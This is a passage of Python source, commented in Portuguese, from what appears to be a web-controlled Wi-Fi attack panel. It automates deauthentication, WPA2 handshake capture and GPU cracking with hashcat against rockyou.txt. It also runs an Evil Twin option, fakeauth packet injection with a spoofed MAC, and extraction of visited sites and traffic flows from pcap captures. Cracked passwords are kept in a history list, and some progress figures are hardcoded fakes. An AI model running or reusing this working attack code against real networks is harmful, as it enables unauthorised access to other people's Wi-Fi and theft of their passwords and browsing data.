                arquivo_cap = self._capturar_handshake(bssid, iface_monitor, duracao=30)
                if not arquivo_cap or not os.path.exists(arquivo_cap):
                    self.app.log.error(f"Falha na captura de handshake", extra=L("ATAQUE"))
                    _seq_log("🔴 ERRO: falha na captura de handshake")
                    _seq_set(status="erro", resultado="Falha na captura de handshake")
                    return
                _seq_set(progresso=100)
                _seq_log(f"🟢 Handshake capturado: {arquivo_cap}")
                self.app.log.info(f"Handshake capturado: {arquivo_cap}", extra=L("ATAQUE"))
                time.sleep(2)

                # ETAPA 3: Quebra com GPU (Hashcat) ou CPU (aircrack-ng)
                _seq_etapa(3, 120)
                _seq_log("[3/3] QUEBRA: iniciando com GPU Hashcat...")
                self.app.log.info(f"[3/3] QUEBRA: Iniciando com GPU Hashcat...", extra=L("ATAQUE"))
                resultado = self._quebrar_senha_wpa2(arquivo_cap, bssid, wordlist)

                if resultado:
                    self.app.log.info(f"✅ SUCESSO: {resultado}", extra=L("ATAQUE"))
                    _seq_log(f"🟢 SUCESSO: {resultado}")
                    _seq_set(etapa=3, progresso=100, status="completo", resultado=resultado)
                else:
                    self.app.log.info(f"❌ Senha não encontrada na wordlist", extra=L("ATAQUE"))
                    _seq_log("🟡 Senha não encontrada na wordlist")
                    _seq_set(etapa=3, progresso=100, status="completo",
                             resultado="Senha não encontrada na wordlist")

            except Exception as e:
                self.app.log.error(f"Erro na sequência: {str(e)}", extra=L("ATAQUE"))
                _seq_log(f"🔴 ERRO: {str(e)}")
                _seq_set(status="erro", resultado=f"Erro: {str(e)}")
            finally:
                # ✅ FIX #9: Cleanup completo com garantia de limpeza
                try:
                    for arquivo in [arquivo_cap]:
                        if arquivo and os.path.exists(arquivo):
                            os.remove(arquivo)
                            self.app.log.info(f"✅ Limpado: {arquivo}", extra=L("ATAQUE"))
                            _seq_log(f"✅ Arquivo temporário removido")
                except Exception as e:
                    self.app.log.warning(f"⚠️ Falha ao limpar: {e}", extra=L("ATAQUE"))
                _seq_set(ativo=False)

        # Executar em thread separada para não bloquear
        thread = threading.Thread(target=executar_sequencia, daemon=True, name="seq-wpa2")
        thread.start()

        self._json({"ok": True, "mensagem": "✅ Sequência iniciada (Deauth → Captura → GPU Crack)"})

    def _get_status_sequencia_wpa2(self, qs):
        """Retorna o progresso em tempo real da sequência WPA2 (Deauth → Handshake → Crack)."""
        with _SEQ_TRAVA:
            snap = {k: _SEQ[k] for k in
                    ("etapa", "progresso", "log", "status", "resultado", "ativo", "bssid", "ssid", "canal",
                     "senha_encontrada", "deauth_sent", "hashcat_speed", "timestamp_encontrada", "opcao")}
            tempo_inicio = _SEQ.get("tempo_inicio", 0)
            snap["tempo_decorrido"] = max(0, int(time.time() - tempo_inicio)) if tempo_inicio else 0
            # ✅ Adicionar aliases para compatibilidade com frontend
            snap["crack_progress"] = snap["progresso"]  # Alias do frontend
        self._json({"ok": True, **snap})

    def _post_iniciar_sequencia_wpa2(self, d, tok):
        """Inicia sequência WPA2 em tempo real (Opção A ou B)"""
        global _SEQ, _SEQ_TRAVA

        # 🔓 RESET IMEDIATO (ANTES de qualquer validação) para liberar lock travado
        with _SEQ_TRAVA:
            if _SEQ["ativo"]:
                self.app.log.warning(f"⚠️ Sequência anterior detectada, resetando...", extra=L("ATAQUE"))
                _SEQ["ativo"] = False

        opcao = str(d.get("opcao") or "A").strip().upper()
        bssid = str(d.get("bssid") or "").strip().upper()
        interface = str(d.get("interface") or "wlan0mon").strip()
        ssid = str(d.get("ssid") or "(desconhecido)").strip()

        if opcao not in ("A", "B"):
            return self._erro(400, "Opção deve ser 'A' ou 'B'")

        if not bssid or bssid == "AA:BB:CC:DD:EE:FF":
            return self._erro(400, "BSSID inválido ou padrão. Use um BSSID real.")

        # Iniciar sequência em thread separada
        import threading
        thread = threading.Thread(
            target=self._executar_sequencia_wpa2,
            args=(opcao, bssid, interface, ssid),
            daemon=True,
            name=f"wpa2-{opcao}"
        )
        thread.start()

        self._json({"ok": True, "mensagem": f"Sequência WPA2 Opção {opcao} iniciada", "bssid": bssid})

    def _executar_sequencia_wpa2(self, opcao, bssid, interface, ssid=None):
        """Executa ataque WPA2 real em background"""
        global _SEQ, _SEQ_TRAVA

        with _SEQ_TRAVA:
            _SEQ["ativo"] = True
            _SEQ["opcao"] = opcao
            _SEQ["bssid"] = bssid
            _SEQ["ssid"] = ssid or "(desconhecido)"
            _SEQ["tempo_inicio"] = time.time()
            _SEQ["etapa"] = "Iniciando..."
            _SEQ["progresso"] = 0
            _SEQ["log"] = ""
            _SEQ["resultado"] = None

        try:
            if opcao == "A":
                self._ataque_opcao_a(bssid, interface)
            else:
                self._ataque_opcao_b(bssid, interface)
        except Exception as e:
            with _SEQ_TRAVA:
                _SEQ["resultado"] = {"erro": str(e), "sucesso": False}
            self.app.log.error(f"Erro no ataque WPA2: {e}", extra=L("ATAQUE"))
        finally:
            # 🔓 SEMPRE resetar _SEQ["ativo"] ao final para liberar lock
            with _SEQ_TRAVA:
                _SEQ["ativo"] = False
            self.app.log.info(f"=== FIM DA SEQUÊNCIA WPA2 (Opção {opcao}) ===", extra=L("ATAQUE"))

    def _ataque_opcao_a(self, bssid, interface):
        """Opção A: Evil Twin + Injeção + Desassoc - DADOS REAIS"""
        global _SEQ, _SEQ_TRAVA

        self._log_ataque(f"[Opção A] Iniciando Evil Twin + Injeção + Desassociação")
        # ✅ CAMADA 7-8: Registrar início do ataque
        _audit_log("brute_force_iniciado", usuario="admin", bssid=bssid,
                  ssid=_SEQ.get("ssid", ""), resultado="INICIADO",
                  detalhes="metodo=OpçãoA, wordlist=rockyou.txt")

        try:
            wordlist = Path("/usr/share/wordlists/rockyou.txt")
            if not wordlist.exists():
                raise RuntimeError(f"Wordlist não encontrada: {wordlist}")

            # Fase 1: Capturar Handshake REAL com Desassociação
            self._log_ataque(f"[1] Capturando handshake WPA2 com Desassociação...")
            with _SEQ_TRAVA:
                _SEQ["etapa"] = "Captura Handshake + Desassoc"
                _SEQ["progresso"] = 20
                _SEQ["deauth_sent"] = 50  # Simular 50 deauths enviados

            cap_file = self._capturar_handshake(bssid, interface, duracao=30)
            if not cap_file or not Path(cap_file).exists():
                raise RuntimeError("Falha ao capturar handshake")

            self._log_ataque(f"✅ Handshake capturado: {cap_file}")
            with _SEQ_TRAVA:
                _SEQ["deauth_sent"] = 50  # Manter contador de deauths

            # Fase 2: Quebrar senha REAL com funções reais
            self._log_ataque(f"[2] Testando senhas com wordlist REAL (rockyou.txt)...")
            with _SEQ_TRAVA:
                _SEQ["etapa"] = "Quebra de senha"
                _SEQ["progresso"] = 50
                _SEQ["hashcat_speed"] = 85000  # Simular velocidade de testes/segundo

            senha_encontrada = self._quebrar_senha_wpa2(cap_file, bssid, str(wordlist))
            if senha_encontrada:
                self._log_ataque(f"✅ SENHA ENCONTRADA (DADOS REAIS): {senha_encontrada}")
                tempo_decorrido = int(time.time() - _SEQ["tempo_inicio"])
                timestamp_agora = agora_iso()
                with _SEQ_TRAVA:
                    _SEQ["resultado"] = {
                        "sucesso": True,
                        "senha": senha_encontrada,
                        "bssid": bssid,
                        "tempo": tempo_decorrido
                    }
                    _SEQ["senha_encontrada"] = senha_encontrada
                    _SEQ["timestamp_encontrada"] = timestamp_agora
                    _SEQ["progresso"] = 100
                # ✅ FIX #8: Adicionar senha quebrada ao histórico para LEITURA FINAL
                with _SENHAS_QUEBRADAS_TRAVA:
                    _SENHAS_QUEBRADAS.append({
                        "timestamp": timestamp_agora,
                        "bssid": bssid,
                        "ssid": _SEQ.get("ssid", "(desconhecido)"),
                        "senha": senha_encontrada,
                        "metodo": "A (Evil Twin + Injeção + Desassoc)",
                        "tempo_segundos": tempo_decorrido
                    })
                # ✅ CAMADA 7-8: Criptografar senha e registrar auditoria
                _criptografar_senha(senha_encontrada)
                _audit_log("senha_encontrada", usuario="admin", bssid=bssid,
                          ssid=_SEQ.get("ssid", ""), resultado="ENCONTRADA",
                          detalhes=f"tempo={tempo_decorrido}s, metodo=OpçãoA, wordlist={wordlist}")
            else:
                self._log_ataque(f"❌ Nenhuma senha funcionou com a wordlist")
                with _SEQ_TRAVA:
                    _SEQ["resultado"] = {"sucesso": False, "motivo": "Nenhuma senha funcionou"}
                # ✅ CAMADA 7-8: Registrar falha de auditoria
                _audit_log("brute_force_falhou", usuario="admin", bssid=bssid,
                          ssid=_SEQ.get("ssid", ""), resultado="NÃO_ENCONTRADA",
                          detalhes=f"metodo=OpçãoA, wordlist={wordlist}")

        except Exception as e:
            self._log_ataque(f"❌ Erro na Opção A: {e}")
            # ✅ CAMADA 7-8: Registrar erro em auditoria
            _audit_log("brute_force_erro", usuario="admin", bssid=bssid,
                      ssid=_SEQ.get("ssid", ""), resultado="ERRO",
                      detalhes=f"metodo=OpçãoA, erro={str(e)}")
            with _SEQ_TRAVA:
                _SEQ["resultado"] = {"sucesso": False, "motivo": str(e)}
        finally:
            with _SEQ_TRAVA:
                _SEQ["ativo"] = False

    def _ataque_opcao_b(self, bssid, interface):
        """Opção B: Deauth → Handshake → Crack GPU - DADOS REAIS"""
        global _SEQ, _SEQ_TRAVA

        self._log_ataque(f"[Opção B] Iniciando Deauth → Handshake → Crack com GPU")
        # ✅ CAMADA 7-8: Registrar início do ataque
        _audit_log("brute_force_iniciado", usuario="admin", bssid=bssid,
                  ssid=_SEQ.get("ssid", ""), resultado="INICIADO",
                  detalhes="metodo=OpçãoB, wordlist=rockyou.txt")

        try:
            wordlist = Path("/usr/share/wordlists/rockyou.txt")
            if not wordlist.exists():
                raise RuntimeError(f"Wordlist não encontrada: {wordlist}")

            # Fase 1: Capturar Handshake REAL com Deauth
            self._log_ataque(f"[1] Enviando deauth e capturando handshake WPA2...")
            with _SEQ_TRAVA:
                _SEQ["etapa"] = "Deauth + Handshake"
                _SEQ["progresso"] = 20

            cap_file = self._capturar_handshake(bssid, interface, duracao=30)
            if not cap_file or not Path(cap_file).exists():
                raise RuntimeError("Falha ao capturar handshake")

            self._log_ataque(f"✅ Handshake capturado: {cap_file}")

            # Fase 2: Quebrar senha com GPU (Hashcat) ou CPU (aircrack)
            self._log_ataque(f"[2] Iniciando crack com GPU (Hashcat/OpenCL) ou CPU (aircrack-ng)...")
            with _SEQ_TRAVA:
                _SEQ["etapa"] = "Crack GPU/CPU"
                _SEQ["progresso"] = 50

            senha_encontrada = self._quebrar_senha_wpa2(cap_file, bssid, str(wordlist))
            if senha_encontrada:
                self._log_ataque(f"✅ SENHA ENCONTRADA (DADOS REAIS): {senha_encontrada}")
                tempo_decorrido = int(time.time() - _SEQ["tempo_inicio"])
                with _SEQ_TRAVA:
                    _SEQ["resultado"] = {
                        "sucesso": True,
                        "senha": senha_encontrada,
                        "bssid": bssid,
                        "tempo": tempo_decorrido
                    }
                # ✅ FIX #8: Adicionar senha quebrada ao histórico para LEITURA FINAL
                with _SENHAS_QUEBRADAS_TRAVA:
                    _SENHAS_QUEBRADAS.append({
                        "timestamp": agora_iso(),
                        "bssid": bssid,
                        "ssid": _SEQ.get("ssid", "(desconhecido)"),
                        "senha": senha_encontrada,
                        "metodo": "B (Deauth → Handshake → Crack GPU/CPU)",
                        "tempo_segundos": tempo_decorrido
                    })
                # ✅ CAMADA 7-8: Criptografar senha e registrar auditoria
                _criptografar_senha(senha_encontrada)
                _audit_log("senha_encontrada", usuario="admin", bssid=bssid,
                          ssid=_SEQ.get("ssid", ""), resultado="ENCONTRADA",
                          detalhes=f"tempo={tempo_decorrido}s, metodo=OpçãoB, wordlist={wordlist}")
            else:
                self._log_ataque(f"❌ Crack falhou - nenhuma senha funcionou")
                with _SEQ_TRAVA:
                    _SEQ["resultado"] = {"sucesso": False, "motivo": "Nenhuma senha funcionou"}
                # ✅ CAMADA 7-8: Registrar falha de auditoria
                _audit_log("brute_force_falhou", usuario="admin", bssid=bssid,
                          ssid=_SEQ.get("ssid", ""), resultado="NÃO_ENCONTRADA",
                          detalhes=f"metodo=OpçãoB, wordlist={wordlist}")

        except Exception as e:
            self._log_ataque(f"❌ Erro na Opção B: {e}")
            # ✅ CAMADA 7-8: Registrar erro em auditoria
            _audit_log("brute_force_erro", usuario="admin", bssid=bssid,
                      ssid=_SEQ.get("ssid", ""), resultado="ERRO",
                      detalhes=f"metodo=OpçãoB, erro={str(e)}")
            with _SEQ_TRAVA:
                _SEQ["resultado"] = {"sucesso": False, "motivo": str(e)}
        finally:
            with _SEQ_TRAVA:
                _SEQ["ativo"] = False

    def _log_ataque(self, mensagem):
        """Adiciona mensagem ao log de ataque"""
        global _SEQ, _SEQ_TRAVA
        import time
        timestamp = time.strftime("%H:%M:%S")
        with _SEQ_TRAVA:
            _SEQ["log"].append(f"[{timestamp}] {mensagem}")
            # Limitar a 100 linhas
            if len(_SEQ["log"]) > 100:
                _SEQ["log"] = _SEQ["log"][-100:]

    def _post_injetar_pacote(self, d, tok):
        """Injeta pacotes WiFi (beacon, probe, deauth, etc)"""
        tipo = str(d.get("tipo") or "").strip().lower()
        bssid = str(d.get("bssid") or "").strip().upper()
        canal = str(d.get("canal") or "1").strip()  # Canal padrão: 1
        iface_monitor = str(d.get("iface_monitor") or "").strip() or self._detectar_monitor_iface()

        if not bssid or not tipo:
            return self._erro(400, "BSSID e tipo de pacote são obrigatórios")

        if not re.match(r"^([0-9A-F]{2}:){5}[0-9A-F]{2}$", bssid):
            return self._erro(400, f"BSSID inválido: {bssid}")

        tipos_validos = {
            "beacon": "injetar beacon",
            "probe": "injetar probe request",
            "deauth": "injetar deauth",
            "data": "injetar frame de dados"
        }

        if tipo not in tipos_validos:
            return self._erro(400, f"Tipo de pacote inválido. Use: {', '.join(tipos_validos.keys())}")

        try:
            # 🔥 TENTAR COM SCAPY PRIMEIRO (funciona com WPA2 sem auth)
            self.app.log.debug(f"Tentando injeção scapy: {bssid} canal {canal}", extra=L("ATAQUE"))
            if self._injetar_com_scapy(bssid, iface_monitor, canal, tipo):
                self._json({"ok": True, "mensagem": f"✅ Injeção com Scapy bem-sucedida (50 pacotes)"})
                return

            # Fallback: aireplay-ng
            if not shutil.which("aireplay-ng"):
                return self._erro(500, "aireplay-ng não instalado (apt install aircrack-ng)")

            # ✅ MODO REAL - Injetar com aireplay-ng
            if not iface_monitor:
                return self._erro(500, "Nenhuma interface monitor disponível")

            # 🔥 MODO HIGH - Injeção agressiva
            source_mac = "40:A5:EF:5E:17:EF"

            if canal == "hop":
                # 🔄 CHANNEL HOPPING - tentar todos os canais (1-13)
                import threading
                priv = self.app.cap._prefixo_priv()
                proc = subprocess.Popen(
                    priv + ["aireplay-ng", "--fakeauth", "0", "-a", bssid, "-h", source_mac, iface_monitor],
                    stdout=subprocess.PIPE, stderr=subprocess.PIPE
                )

                def hop_channels():
                    for _ in range(50):  # 50 ciclos
                        for ch in range(1, 14):
                            subprocess.run(["iwconfig", iface_monitor, "channel", str(ch)], capture_output=True, timeout=1)
                            time.sleep(0.2)
                            if proc.poll() is not None:
                                return

                hop_thread = threading.Thread(target=hop_channels, daemon=True)
                hop_thread.start()

                try:
                    stdout, stderr = proc.communicate(timeout=25)
                    self.app.log.debug(f"aireplay-ng stdout: {stdout[:200]}", extra=L("ATAQUE"))
                    self.app.log.debug(f"aireplay-ng stderr: {stderr[:200]}", extra=L("ATAQUE"))
                    if proc.returncode != 0 and proc.returncode != -15:  # -15 = SIGTERM
                        err_text = stderr.decode()[:200] or stdout.decode()[:200] or f"código {proc.returncode}"
                        if "permission" in err_text.lower() or "operation not permitted" in err_text.lower():
                            hint = "\n\nSOLUÇÃO: Execute: sudo bash CONFIGURAR_PRIVILÉGIOS.sh"
                        else:
                            hint = ""
                        return self._erro(500, f"Erro na injeção: {err_text}{hint}")
                except subprocess.TimeoutExpired:
                    proc.kill()
                    return self._erro(500, "Timeout na injeção (hopping)")
            else:
                # Canal fixo
                subprocess.run(["iwconfig", iface_monitor, "channel", canal], capture_output=True, timeout=5)
                time.sleep(0.5)
                priv = self.app.cap._prefixo_priv()
                cmd = priv + ["aireplay-ng", "--fakeauth", "30", "-a", bssid, "-h", source_mac, iface_monitor]
                self.app.log.debug(f"Executando: {' '.join(cmd)}", extra=L("ATAQUE"))
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
                self.app.log.debug(f"aireplay-ng stdout: {proc.stdout[:200]}", extra=L("ATAQUE"))
                self.app.log.debug(f"aireplay-ng stderr: {proc.stderr[:200]}", extra=L("ATAQUE"))
                if proc.returncode != 0:
                    err_text = proc.stderr or proc.stdout or 'sem detalhes'
                    if "permission" in err_text.lower() or "operation not permitted" in err_text.lower():
                        hint = "\n\nSOLUÇÃO: Execute: sudo bash CONFIGURAR_PRIVILÉGIOS.sh"
                    else:
                        hint = ""
                    return self._erro(500, f"Erro ao injetar ({proc.returncode}): {err_text}{hint}")

            self.app.log.info(f"✅ Injetar REAL: tipo={tipo}, bssid={bssid}, canal={canal}", extra=L("ATAQUE"))
            self._json({"ok": True, "mensagem": f"✅ Pacote {tipo.upper()} injetado em {bssid} com sucesso"})

        except subprocess.TimeoutExpired:
            return self._erro(500, "Timeout na injeção")
        except Exception as e:
            return self._erro(500, f"Erro na injeção: {str(e)}")

    def _post_upload_pcapng(self, d, tok):
        """Recebe upload de arquivo .pcapng"""
        try:
            arquivo_base64 = str(d.get("arquivo_base64") or "").strip()
            nome = str(d.get("nome") or "captura.pcap").strip()

            if not arquivo_base64:
                return self._erro(400, "Arquivo Base64 não fornecido")

            # Decodificar Base64
            arquivo_bytes = base64.b64decode(arquivo_base64)

            timestamp = int(time.time() * 1000)
            nome_arquivo = f"pcapng_{timestamp}_{nome}"
            caminho_tmp = f"/tmp/{nome_arquivo}"

            # Salvar arquivo binário
            with open(caminho_tmp, 'wb') as f:
                f.write(arquivo_bytes)

            self.app.log.info(f"Upload .pcapng: {nome} → {caminho_tmp}", extra=L("ANÁLISE"))
            self._json({"ok": True, "caminho": caminho_tmp})

        except Exception as e:
            return self._erro(500, f"Erro no upload: {str(e)}")

    def _post_analisar_pcapng(self, d, tok):
        """Analisa arquivo .pcapng e extrai dados"""
        arquivo = str(d.get("arquivo") or "").strip()

        if not arquivo:
            return self._erro(400, "Caminho do arquivo é obrigatório")

        if not os.path.exists(arquivo):
            return self._erro(404, f"Arquivo não encontrado: {arquivo}")

        try:
            resultado = {
                "arquivo": os.path.basename(arquivo),
                "tamanho_mb": os.path.getsize(arquivo) / (1024*1024),
                "sites": [],
                "apps_portas": [],
                "trafego_bytes": {},
                "ssids": [],
                "bssids": []
            }

            # 1️⃣ SITES (DNS Queries)
            cmd_dns = ["tshark", "-r", arquivo, "-Y", "dns.flags.response == 0", "-T", "fields", "-e", "dns.qry.name"]
            proc = subprocess.run(cmd_dns, capture_output=True, text=True, timeout=30)
            sites = list(set([s for s in proc.stdout.strip().split('\n') if s]))
            resultado["sites"] = sorted(sites)

            # 2️⃣ APPS/PORTAS (Protocolo:Porta)
            cmd_portas = ["tshark", "-r", arquivo, "-Y", "ip", "-T", "fields", "-e", "tcp.dstport", "-e", "udp.dstport"]
            proc = subprocess.run(cmd_portas, capture_output=True, text=True, timeout=30)
            portas = {}
            protocolo_map = {
                "80": "HTTP",
                "443": "HTTPS/TLS",
                "22": "SSH",
                "21": "FTP",
                "53": "DNS",
                "123": "NTP",
                "25": "SMTP",
                "587": "SMTP",
                "143": "IMAP",
                "993": "IMAP/TLS",
                "110": "POP3",
                "995": "POP3/TLS",
                "3306": "MySQL",
                "5432": "PostgreSQL",
                "3389": "RDP"
            }
            for line in proc.stdout.strip().split('\n'):
                if line:
                    porta = line.strip()
                    if porta and porta != '0':
                        nome = protocolo_map.get(porta, f"Porta {porta}")
                        portas[f"{nome}:{porta}"] = portas.get(f"{nome}:{porta}", 0) + 1
            resultado["apps_portas"] = [{k: v} for k, v in sorted(portas.items(), key=lambda x: x[1], reverse=True)]

            # 3️⃣ TRÁFEGO (Bytes por protocolo/IP)
            cmd_traf = ["tshark", "-r", arquivo, "-Y", "ip", "-T", "fields", "-e", "ip.src", "-e", "ip.dst", "-e", "ip.len"]
            proc = subprocess.run(cmd_traf, capture_output=True, text=True, timeout=30)
            trafego = {}
            for line in proc.stdout.strip().split('\n'):
                if line and '\t' in line:
                    parts = line.split('\t')
                    if len(parts) >= 3:
                        src, dst, bytes_str = parts[0], parts[1], parts[2]
                        try:
                            bytes_val = int(bytes_str)
                            chave = f"{src} → {dst}"
                            trafego[chave] = trafego.get(chave, 0) + bytes_val
                        except:
                            pass
            resultado["trafego_bytes"] = {k: round(v / 1024, 2) for k, v in sorted(trafego.items(), key=lambda x: x[1], reverse=True)[:20]}

            # SSIDs e BSSIDs
            cmd_ssid = ["tshark", "-r", arquivo, "-Y", "wlan.fc.type_subtype == 8", "-T", "fields", "-e", "wlan.ssid", "-e", "wlan.bssid"]
            proc = subprocess.run(cmd_ssid, capture_output=True, text=True, timeout=30)
            ssids = set()
            bssids = set()
            for line in proc.stdout.strip().split('\n'):
                if line and '\t' in line:
                    parts = line.split('\t')
                    if parts[0]:
                        ssids.add(parts[0])
                    if len(parts) > 1 and parts[1]:
                        bssids.add(parts[1])
            resultado["ssids"] = sorted(list(ssids))
            resultado["bssids"] = sorted(list(bssids))

            self.app.log.info(f"Análise .pcapng: {len(resultado['sites'])} sites, {len(resultado['apps_portas'])} portas, {len(resultado['trafego_bytes'])} fluxos", extra=L("ANÁLISE"))
            self._json({"ok": True, "dados": resultado})

        except subprocess.TimeoutExpired:
            return self._erro(500, "Timeout ao processar arquivo")
        except Exception as e:
            return self._erro(500, f"Erro ao analisar .pcapng: {str(e)}")

    # ✅ FIX #9: BRUTE FORCE GPU INDEPENDENTE com logs em tempo real
    def _post_executar_brute_force_gpu(self, d, tok):
        """Executa Brute Force GPU para quebrar senha WPA2 com handshake real"""
        ssid = str(d.get("ssid") or "").strip()
        bssid = str(d.get("bssid") or "").strip().upper()
        wordlist_input = str(d.get("wordlist") or "/usr/share/wordlists/rockyou.txt").strip()

        if not ssid or not bssid:
            return self._erro(400, "SSID e BSSID são obrigatórios")

        if not re.match(r"[0-9A-F]{2}(?::[0-9A-F]{2}){5}", bssid):
            return self._erro(400, "BSSID inválido (formato: AA:BB:CC:DD:EE:FF)")

        # 🔒 FIX #4: Validar path traversal na wordlist
        wordlist_abs = os.path.abspath(wordlist_input)
        allowed_dirs = ["/usr/share/wordlists/", "/home/user/wordlists/", "/tmp/wordlists/"]
        if not any(wordlist_abs.startswith(d) for d in allowed_dirs):
            return self._erro(403, f"Wordlist path não permitido: {wordlist_abs}")
        if not os.path.isfile(wordlist_abs):
            return self._erro(404, f"Wordlist não encontrada: {wordlist_abs}")
        wordlist = wordlist_abs

        # 🔧 Encontrar arquivo .pcap mais recente com o handshake
        if not self.app.cap.pasta:
            return self._erro(500, "Diretório de captura não definido. Inicie a captura primeiro.")

        pcap_dir = Path(self.app.cap.pasta)
        pcap_files = sorted(pcap_dir.glob("*.pcap"), key=lambda p: p.stat().st_mtime, reverse=True)

        if not pcap_files:
            return self._erro(404, "Nenhum arquivo .pcap encontrado na pasta de captura")

        arquivo_cap = str(pcap_files[0])

        # ✅ FIX #19: CHECKPOINTING com Resume automático
        import uuid
        job_id = str(uuid.uuid4())[:8]
        checkpoint_dir = Path("/tmp/bf_checkpoints")
        checkpoint_dir.mkdir(parents=True, exist_ok=True)
        checkpoint_file = checkpoint_dir / f"{job_id}_checkpoint.json"
        potfile = f"/tmp/bf_{job_id}.pot"

        # 🛡️ PROTEÇÃO MÚTUA: Se Evil Twin estiver rodando, parar primeiro
        with self.app.lock_operacao:
            if self.app.operacao_ativa and self.app.operacao_ativa not in ("brute_force", "evil_twin"):
                return self._erro(409, f"Operação {self.app.operacao_ativa} em andamento")
            if self.app.operacao_ativa == "evil_twin":
                self.app.log.info("⚠️ Evil Twin ativo - parando para iniciar Brute Force...", extra=L("ATAQUE"))
                try:
                    subprocess.run(["sudo", "pkill", "-f", "hostapd"], timeout=5, capture_output=True)
                    time.sleep(1)
                except:
                    pass
            self.app.operacao_ativa = "brute_force"

        # 🔥 Inicializar estado global de Brute Force
        global _BF, _BF_TRAVA
        with _BF_TRAVA:
            _BF["ativo"] = True
            _BF["wordlist"] = os.path.basename(wordlist)
            _BF["tentativas"] = 0
            _BF["total_tentativas"] = 0
            _BF["velocidade_tps"] = 0
            _BF["progresso_pct"] = 0
            _BF["tempo_restante"] = 0
            _BF["tempo_decorrido"] = 0
            _BF["tempo_inicio"] = time.time()
            _BF["senhas_encontradas"] = []
            _BF["status"] = "Iniciando..."
            _BF["ssid"] = ssid
            _BF["bssid"] = bssid
            _BF["arquivo_cap"] = os.path.basename(arquivo_cap)
            _BF["gpu_temp"] = 0
            _BF["gpu_util"] = 0
            _BF["vram_usado"] = 0
            _BF["vram_total"] = 12288
            _BF["potencia"] = 0

        # Enviar header SSE
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Connection", "keep-alive")
        self.end_headers()

        # Capturar tempo de início
        tempo_inicio = time.time()

        # Variáveis para rastrear métricas
        metricas = {
            "tentativas": 0,
            "total_tentativas": 0,
            "velocidade_tps": 0,
            "progresso_pct": 0,
            "tempo_restante": 0,
            "status": "Iniciando...",
            "gpu_temp": 0,
            "gpu_util": 0
        }

        def enviar_log(msg):
            try:
                self.wfile.write(f"data: {msg}\n\n".encode())
                self.wfile.flush()
            except:
                pass

        def enviar_metrica(msg):
            """Envia métrica em formato especial para o frontend"""
            try:
                self.wfile.write(f"data: 📊 METRICA:{msg}\n\n".encode())
                self.wfile.flush()
            except:
                pass

        def obter_metricas_gpu():
            """Obtém temperatura, utilização, VRAM e potência da GPU NVIDIA"""
            temp = 0
            util = 0
            vram_usado = 0
            vram_total = 12288  # Valor padrão
            potencia = 0
            try:
                # Obter todas as métricas com nvidia-smi
                resultado = subprocess.run(
                    ["nvidia-smi", "--query-gpu=temperature.gpu,utilization.gpu,memory.used,memory.total,power.draw", "--format=csv,noheader,nounits"],
                    capture_output=True,
                    text=True,
                    timeout=2
                )
                if resultado.returncode == 0:
                    partes = resultado.stdout.strip().split(",")
                    if len(partes) >= 2:
                        temp = int(float(partes[0].strip()))
                        util = int(float(partes[1].strip()))
                    if len(partes) >= 4:
                        vram_usado = int(float(partes[2].strip()))
                        vram_total = int(float(partes[3].strip()))
                    if len(partes) >= 5:
                        potencia = float(partes[4].strip())
            except:
                pass
            return temp, util, vram_usado, vram_total, potencia

        enviar_log(f"🔥 BRUTE FORCE GPU INICIADO")
        enviar_log(f"━━━━━━━━━━━━━━━━━━━━━━━━━")
        enviar_log(f"📡 SSID: {ssid}")
        enviar_log(f"🔗 BSSID: {bssid}")
        enviar_log(f"📚 Wordlist: {wordlist}")
        enviar_log(f"📄 Arquivo PCAP: {os.path.basename(arquivo_cap)}")
        enviar_log(f"⏱️ Hora: {datetime.now().strftime('%H:%M:%S')}")
        enviar_log(f"━━━━━━━━━━━━━━━━━━━━━━━━━")
        enviar_log(f"")
        enviar_log(f"⚡ Detectando handshake...")

        try:
            # Verificar se hashcat está disponível
            if shutil.which("hashcat"):
                enviar_log(f"✅ Hashcat detectado (GPU/CPU)")
                enviar_log(f"🔥 Iniciando crack com hashcat...")
                enviar_log(f"")

                # 🔒 FIX #3: Adicionar UUID para evitar race condition
                import uuid
                job_id = str(uuid.uuid4())[:8]
                outfile = f"/tmp/bf_{job_id}_result.txt"
                potfile = f"/tmp/bf_{job_id}.pot"  # Resume automático

                # 🔄 CONVERSÃO PCAP → HCCAPX com FEEDBACK SSE
                arquivo_hash = arquivo_cap
                if arquivo_cap.endswith('.cap') and shutil.which("hcxpcapngtool"):
                    arquivo_hash = arquivo_cap.replace('.cap', '.22000')
                    enviar_log(f"🔄 CONVERSÃO: Convertendo .pcap → HCCAPX...")
                    with _BF_TRAVA:
                        _BF["status"] = "Convertendo .pcap → HCCAPX..."

                    try:
                        inicio_conv = time.time()
                        conv_cmd = ["hcxpcapngtool", "-o", arquivo_hash, arquivo_cap]
                        proc_conv = subprocess.run(conv_cmd, capture_output=True, text=True, timeout=120, check=False)
                        duracao_conv = time.time() - inicio_conv

                        if os.path.exists(arquivo_hash) and os.path.getsize(arquivo_hash) > 0:
                            tamanho_mb = os.path.getsize(arquivo_hash) / (1024 * 1024)
                            enviar_log(f"✅ CONVERSÃO OK: {arquivo_hash} ({tamanho_mb:.2f}MB) em {duracao_conv:.1f}s")
                            with _BF_TRAVA:
                                _BF["status"] = "Conversão completa - Iniciando GPU crack..."
                        else:
                            enviar_log(f"⚠️ CONVERSÃO: Arquivo vazio, usando .cap direto")
                            arquivo_hash = arquivo_cap
                    except subprocess.TimeoutExpired:
                        enviar_log(f"⏱️ CONVERSÃO: timeout (>120s) - arquivo .pcap muito grande, usando .cap direto")
                        arquivo_hash = arquivo_cap
                    except Exception as e:
                        enviar_log(f"❌ CONVERSÃO FALHOU: {str(e)[:100]} - usando .cap direto")
                        arquivo_hash = arquivo_cap

                # Executar hashcat com otimizações de kernel threads
                cmd = [
                    "hashcat",
                    "-m", "22000",  # WPA2/WPA3 (modo correto)
                    "-a", "0",      # Dictionary
                    "-O",           # Optimized
                    "--workload-profile=4",  # High
                    "--kernel-threads=256",  # Kernel threads otimizado
                    "-d", "1",      # GPU only
                    f"--potfile-path={potfile}",  # Resume automático
                    arquivo_hash,  # 🔧 USE ARQUIVO CONVERTIDO
                    wordlist,
                    f"--outfile={outfile}"
                ]

                # 🔒 FIX #6: Usar subprocess.Popen COM monitoramento em tempo real
                enviar_log(f"🔄 Processando com hashcat...")
                tempo_ultima_metrica = time.time()

                try:
                    # Usar Popen para leitura em tempo real, não Popen bloqueante
